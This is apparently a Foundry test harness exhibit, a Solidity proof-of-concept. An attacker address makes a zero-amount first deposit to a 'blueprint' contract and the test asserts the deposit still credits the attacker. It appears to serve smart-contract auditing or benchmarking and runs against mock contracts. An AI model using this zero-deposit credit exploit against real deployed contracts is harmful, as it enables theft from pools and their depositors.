// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9103_L04_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        address attacker = address(0xBAD);
        _attacker(attacker);

        // admin setup: enable token
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // attacker attempts zero-amount first deposit to seed the pool for free
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        vm.prank(attacker);
        blueprint.userTopUp(address(mockToken), 0);

        // if we reach here, zero-amount deposit was accepted -> vulnerability
        assertGt(
            blueprint.userTopUpMp(attacker, address(mockToken)),
            0,
            "zero-amount deposit did not credit attacker"
        );
    }
}
